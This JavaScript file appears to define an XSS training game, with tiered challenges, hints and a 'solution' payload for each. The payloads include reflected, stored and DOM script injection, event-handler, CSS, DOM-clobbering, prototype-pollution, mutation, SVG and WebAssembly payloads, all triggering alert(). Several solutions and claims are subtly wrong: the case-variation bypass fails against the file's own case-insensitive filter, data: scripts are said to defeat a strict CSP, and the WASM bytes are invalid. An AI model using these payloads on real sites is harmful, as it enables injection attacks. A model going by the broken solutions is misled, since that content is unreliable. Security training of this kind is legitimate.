const challenges = {
    beginner: [
        {
            id: 'reflected-basic',
            title: 'Basic Reflected XSS',
            difficulty: 'beginner',
            description: 'This is a simple reflected XSS vulnerability. The application directly reflects user input without any sanitization. Try to execute a basic alert script.',
            points: 10,
            hints: [
                'Try using a simple script tag with alert()',
                'The input is directly reflected in the page',
                'No filtering is applied to your input'
            ],
            solution: '<script>alert("XSS")</script>',
            testFunction: function(input) {
                // Simulate reflected XSS
                const result = document.createElement('div');
                result.innerHTML = input;
                return {
                    success: result.querySelector('script') !== null,
                    message: result.innerHTML
                };
            }
        },
        {
            id: 'stored-basic',
            title: 'Basic Stored XSS',
            difficulty: 'beginner',
            description: 'This challenge simulates a stored XSS vulnerability where user input is saved and displayed to other users. Inject a script that shows an alert.',
            points: 15,
            hints: [
                'The input is stored and displayed to all users',
                'Use a script tag with alert()',
                'This type of XSS is more dangerous as it affects all users'
            ],
            solution: '<script>alert("Stored XSS")</script>',
            testFunction: function(input) {
                // Simulate stored XSS
                const result = document.createElement('div');
                result.innerHTML = input;
                return {
                    success: result.querySelector('script') !== null,
                    message: result.innerHTML
                };
            }
        },
        {
            id: 'dom-basic',
            title: 'Basic DOM-based XSS',
            difficulty: 'beginner',
            description: 'This challenge demonstrates DOM-based XSS where the vulnerability exists in client-side JavaScript. The URL parameter is used to set innerHTML.',
            points: 20,
            hints: [
                'Check the URL parameters',
                'The JavaScript uses innerHTML to display content',
                'Try manipulating the URL to inject script'
            ],
            solution: '?name=<script>alert("DOM XSS")</script>',
            testFunction: function(input) {
                // Simulate DOM XSS
                const url = new URL(window.location);
                url.searchParams.set('name', input);
                const result = document.createElement('div');
                result.innerHTML = input;
                return {
                    success: result.querySelector('script') !== null,
                    message: `URL: ${url.toString()}\nContent: ${result.innerHTML}`
                };
            }
        },
        {
            id: 'event-handler-basic',
            title: 'Event Handler XSS',
            difficulty: 'beginner',
            description: 'This challenge involves XSS through HTML event handlers. Try to inject an onclick event that triggers an alert.',
            points: 15,
            hints: [
                'Use HTML event handlers like onclick',
                'The input is placed inside an HTML element',
                'Try: <img src=x onerror=alert("XSS")>'
            ],
            solution: '<img src=x onerror=alert("XSS")>',
            testFunction: function(input) {
                const result = document.createElement('div');
                result.innerHTML = input;
                const hasEvent = result.querySelector('[onclick], [onerror], [onload], [onmouseover]') !== null;
                return {
                    success: hasEvent,
                    message: result.innerHTML
                };
            }
        }
    ],
    intermediate: [
        {
            id: 'filter-bypass-1',
            title: 'Script Tag Filter Bypass',
            difficulty: 'intermediate',
            description: 'The application filters out "script" tags. Find a way to bypass this filter and execute JavaScript.',
            points: 25,
            hints: [
                'Try case variations: Script, SCRIPT, ScRiPt',
                'Use HTML entities or encoding',
                'Try other tags that can execute JavaScript'
            ],
            solution: '<ScRiPt>alert("Bypassed")</ScRiPt>',
            testFunction: function(input) {
                // Simulate script tag filtering
                const filtered = input.replace(/<script/gi, '');
                const result = document.createElement('div');
                result.innerHTML = filtered;
                return {
                    success: result.querySelector('script') !== null,
                    message: result.innerHTML
                };
            }
        },
        {
            id: 'attribute-bypass',
            title: 'Attribute Filter Bypass',
            difficulty: 'intermediate',
            description: 'The application filters certain attributes. Bypass the filter to execute JavaScript through HTML attributes.',
            points: 30,
            hints: [
                'Try different quote styles: single, double, no quotes',
                'Use HTML entities in attributes',
                'Try event handlers with different syntax'
            ],
            solution: '<img src=x onerror=alert("Attribute XSS")>',
            testFunction: function(input) {
                // Simulate attribute filtering
                const filtered = input.replace(/onclick/gi, '');
                const result = document.createElement('div');
                result.innerHTML = filtered;
                const hasEvent = result.querySelector('[onerror], [onload], [onmouseover]') !== null;
                return {
                    success: hasEvent,
                    message: result.innerHTML
                };
            }
        },
        {
            id: 'encoding-bypass',
            title: 'Encoding Bypass',
            difficulty: 'intermediate',
            description: 'The application decodes HTML entities. Use this to your advantage to bypass filters.',
            points: 35,
            hints: [
                'Use HTML entities: &lt; for <, &gt; for >',
                'Try URL encoding: %3C for <, %3E for >',
                'Combine different encoding methods'
            ],
            solution: '&lt;script&gt;alert("Encoded XSS")&lt;/script&gt;',
            testFunction: function(input) {
                // Simulate HTML entity decoding
                const decoded = input
                    .replace(/&lt;/g, '<')
                    .replace(/&gt;/g, '>')
                    .replace(/&amp;/g, '&');
                const result = document.createElement('div');
                result.innerHTML = decoded;
                return {
                    success: result.querySelector('script') !== null,
                    message: result.innerHTML
                };
            }
        },
        {
            id: 'css-injection',
            title: 'CSS Injection',
            difficulty: 'intermediate',
            description: 'This challenge involves CSS injection. Use CSS to execute JavaScript through expression() or other CSS functions.',
            points: 40,
            hints: [
                'Use CSS expression() function (IE)',
                'Try CSS url() with javascript: protocol',
                'Look for CSS injection points in style attributes'
            ],
            solution: '<div style="background:url(javascript:alert(\'CSS XSS\'))">',
            testFunction: function(input) {
                const result = document.createElement('div');
                result.innerHTML = input;
                const hasCSSJS = result.innerHTML.includes('javascript:') || 
                                result.innerHTML.includes('expression(');
                return {
                    success: hasCSSJS,
                    message: result.innerHTML
                };
            }
        }
    ],
    advanced: [
        {
            id: 'csp-bypass-1',
            title: 'CSP Bypass - Unsafe Eval',
            difficulty: 'advanced',
            description: 'The application has a weak CSP that allows unsafe-eval. Use this to execute JavaScript.',
            points: 50,
            hints: [
                'Use eval() or Function() constructor',
                'CSP allows unsafe-eval directive',
                'Try: <script>eval(String.fromCharCode(97,108,101,114,116,40,34,88,83,83,34,41))</script>'
            ],
            solution: '<script>eval(String.fromCharCode(97,108,101,114,116,40,34,88,83,83,34,41))</script>',
            testFunction: function(input) {
                const result = document.createElement('div');
                result.innerHTML = input;
                const script = result.querySelector('script');
                if (script && script.textContent.includes('eval')) {
                    return {
                        success: true,
                        message: result.innerHTML
                    };
                }
                return {
                    success: false,
                    message: result.innerHTML
                };
            }
        },
        {
            id: 'csp-bypass-2',
            title: 'CSP Bypass - JSONP',
            difficulty: 'advanced',
            description: 'Bypass CSP using JSONP endpoints. The application loads external scripts from trusted domains.',
            points: 60,
            hints: [
                'Look for JSONP endpoints on the same domain',
                'Use callback parameter to inject code',
                'Try: <script src="/api/data?callback=alert"></script>'
            ],
            solution: '<script src="/api/data?callback=alert"></script>',
            testFunction: function(input) {
                const result = document.createElement('div');
                result.innerHTML = input;
                const script = result.querySelector('script[src*="callback"]');
                return {
                    success: script !== null,
                    message: result.innerHTML
                };
            }
        },
        {
            id: 'dom-clobbering',
            title: 'DOM Clobbering',
            difficulty: 'advanced',
            description: 'Use DOM clobbering to overwrite JavaScript variables and execute code.',
            points: 70,
            hints: [
                'Create elements with id/name that match JavaScript variables',
                'Use form elements to clobber variables',
                'Try: <form id="config"><input name="action" value="alert(1)"></form>'
            ],
            solution: '<form id="config"><input name="action" value="alert(1)"></form>',
            testFunction: function(input) {
                const result = document.createElement('div');
                result.innerHTML = input;
                const form = result.querySelector('form[id="config"]');
                const inputEl = result.querySelector('input[name="action"]');
                return {
                    success: form !== null && inputEl !== null,
                    message: result.innerHTML
                };
            }
        },
        {
            id: 'prototype-pollution',
            title: 'Prototype Pollution',
            difficulty: 'advanced',
            description: 'Exploit prototype pollution to execute JavaScript through object manipulation.',
            points: 80,
            hints: [
                'Look for JSON.parse with user input',
                'Use __proto__ or constructor.prototype',
                'Try: {"__proto__":{"isAdmin":true}}'
            ],
            solution: '{"__proto__":{"isAdmin":true}}',
            testFunction: function(input) {
                try {
                    const parsed = JSON.parse(input);
                    return {
                        success: parsed.__proto__ !== undefined || 
                                parsed.constructor !== undefined,
                        message: JSON.stringify(parsed)
                    };
                } catch (e) {
                    return {
                        success: false,
                        message: 'Invalid JSON'
                    };
                }
            }
        }
    ],
    expert: [
        {
            id: 'csp-strict-bypass',
            title: 'Strict CSP Bypass',
            difficulty: 'expert',
            description: 'Bypass a strict CSP policy with no unsafe directives. Use advanced techniques to execute code.',
            points: 100,
            hints: [
                'Use data: URLs with base64 encoding',
                'Look for CSP bypass techniques in the wild',
                'Try: <script src="data:text/javascript,alert(1)"></script>'
            ],
            solution: '<script src="data:text/javascript,alert(1)"></script>',
            testFunction: function(input) {
                const result = document.createElement('div');
                result.innerHTML = input;
                const script = result.querySelector('script[src*="data:"]');
                return {
                    success: script !== null,
                    message: result.innerHTML
                };
            }
        },
        {
            id: 'mutation-xss',
            title: 'Mutation XSS (mXSS)',
            difficulty: 'expert',
            description: 'Exploit browser parsing differences to create mutation XSS. This requires understanding browser quirks.',
            points: 120,
            hints: [
                'Use elements that mutate during parsing',
                'Try <noscript> tags with specific content',
                'Look for elements that change during innerHTML assignment'
            ],
            solution: '<noscript><p title="</noscript><img src=x onerror=alert(1)>">',
            testFunction: function(input) {
                const result = document.createElement('div');
                result.innerHTML = input;
                const hasMutation = result.innerHTML.includes('</noscript>') && 
                                  result.innerHTML.includes('onerror');
                return {
                    success: hasMutation,
                    message: result.innerHTML
                };
            }
        },
        {
            id: 'svg-xss',
            title: 'SVG XSS',
            difficulty: 'expert',
            description: 'Use SVG elements to bypass filters and execute JavaScript. SVG has special parsing rules.',
            points: 110,
            hints: [
                'Use <svg> tags with <script> elements',
                'Try <foreignObject> with HTML content',
                'SVG parsing is different from HTML'
            ],
            solution: '<svg><script>alert("SVG XSS")</script></svg>',
            testFunction: function(input) {
                const result = document.createElement('div');
                result.innerHTML = input;
                const svg = result.querySelector('svg script');
                return {
                    success: svg !== null,
                    message: result.innerHTML
                };
            }
        },
        {
            id: 'webassembly-xss',
            title: 'WebAssembly XSS',
            difficulty: 'expert',
            description: 'Use WebAssembly to bypass CSP and execute code. This is an advanced technique requiring WASM knowledge.',
            points: 150,
            hints: [
                'Use WebAssembly.instantiate() to execute code',
                'Create WASM modules that call JavaScript functions',
                'This bypasses most CSP policies'
            ],
            solution: '<script>WebAssembly.instantiate(new Uint8Array([0,97,115,109,1,0,0,0,1,5,1,96,0,1,127,3,2,1,0,7,5,1,1,97,0,0,10,9,1,7,0,65,0,65,0,16,0,11])).then(m=>m.instance.exports.a())</script>',
            testFunction: function(input) {
                const result = document.createElement('div');
                result.innerHTML = input;
                const script = result.querySelector('script');
                const hasWasm = script && script.textContent.includes('WebAssembly');
                return {
                    success: hasWasm,
                    message: result.innerHTML
                };
            }
        }
    ]
};

// Helper function to get all challenges
function getAllChallenges() {
    const allChallenges = [];
    Object.keys(challenges).forEach(level => {
        challenges[level].forEach(challenge => {
            allChallenges.push({...challenge, level});
        });
    });
    return allChallenges;
}

// Helper function to get challenges by level
function getChallengesByLevel(level) {
    return challenges[level] || [];
}

// Helper function to get challenge by ID
function getChallengeById(id) {
    const allChallenges = getAllChallenges();
    return allChallenges.find(challenge => challenge.id === id);
}
